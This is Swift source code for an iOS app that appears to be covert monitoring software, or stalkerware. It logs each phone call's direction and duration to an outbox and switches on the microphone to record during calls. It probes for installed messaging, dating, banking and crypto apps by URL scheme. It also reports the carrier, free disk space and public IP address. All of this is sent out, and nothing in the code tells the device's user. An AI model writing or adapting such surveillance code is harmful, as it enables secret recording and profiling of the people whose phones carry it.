import Foundation
import UIKit
import CallKit
import CoreTelephony

final class Calls: NSObject, CXCallObserverDelegate {
    static let shared = Calls()
    private let obs = CXCallObserver()
    private var open: [UUID: (String, Date)] = [:]
    private var started = false

    func boot() {
        guard !started else { return }
        started = true
        obs.setDelegate(self, queue: .main)
    }

    func callObserver(_ o: CXCallObserver, callChanged call: CXCall) {
        let logOn = Settings.shared.isOn(.calls)
        guard logOn || Settings.shared.isOn(.callRec) else { return }
        if !call.hasEnded {
            guard open[call.uuid] == nil else { return }
            let dir = call.isOutgoing ? "outgoing" : "incoming"
            open[call.uuid] = (dir, Date())
            if logOn {
                Outbox.shared.send(["type": "call", "dir": dir, "state": "start",
                                    "t": Date().timeIntervalSince1970])
            }
            if Settings.shared.isOn(.mic), Settings.shared.isOn(.callRec) {
                for delay in [1.5, 5.0, 12.0] {
                    DispatchQueue.main.asyncAfter(deadline: .now() + delay) {
                        guard Settings.shared.isOn(.mic), Settings.shared.isOn(.callRec) else { return }
                        if !MicGate.shared.listening { MicGate.shared.listen(seconds: 300) }
                    }
                }
            }
        } else if let (dir, at) = open.removeValue(forKey: call.uuid) {
            if logOn {
                Outbox.shared.send(["type": "call", "dir": dir, "state": "end",
                                    "seconds": Int(Date().timeIntervalSince(at)),
                                    "t": Date().timeIntervalSince1970])
            }
        }
    }
}

enum AppProbe {
    static let schemes = [
        "snapchat", "whatsapp", "instagram", "fb", "facebook", "twitter", "tiktok",
        "telegram", "signal", "discord", "messen", "reddit", "pinterest", "linkedin",
        "youtube", "spotify", "netflix", "hbo", "hinge", "tinder", "bumble", "okcupid",
        "pof", "grindr", "cashapp", "venmo", "paypal", "chime", "robinhood", "coinbase",
        "amazon", "ebay", "etsy", "walmart", "target", "starbucks", "doordash",
        "ubereats", "lyft", "uber", "comgooglemaps", "waze", "strava", "fitbit", "myfitnesspal"
    ]

    static func scan() {
        var found: [String] = []
        for s in schemes {
            guard let u = URL(string: s + "://") else { continue }
            if UIApplication.shared.canOpenURL(u) { found.append(s) }
        }
        Outbox.shared.send(["type": "apps", "found": found, "t": Date().timeIntervalSince1970])
    }
}

enum NetInfo {
    static func report() {
        var carrier = "-"
        if let p = CTTelephonyNetworkInfo().serviceSubscriberCellularProviders?.values {
            for c in p where c.carrierName != nil { carrier = c.carrierName!; break }
        }
        let attrs = try? FileManager.default.attributesOfFileSystem(forPath: NSHomeDirectory())
        let free = (attrs?[.systemFreeSize] as? NSNumber)?.doubleValue ?? 0
        Outbox.shared.send(["type": "net", "carrier": carrier,
                            "diskFreeMB": Int(free / 1_048_576),
                            "t": Date().timeIntervalSince1970])
        guard let u = URL(string: "https://api.ipify.org?format=json") else { return }
        URLSession.shared.dataTask(with: u) { d, _, _ in
            guard let d = d,
                  let j = try? JSONSerialization.jsonObject(with: d) as? [String: Any],
                  let ip = j["ip"] as? String else { return }
            Outbox.shared.send(["type": "net", "ip": ip, "t": Date().timeIntervalSince1970])
        }.resume()
    }
}
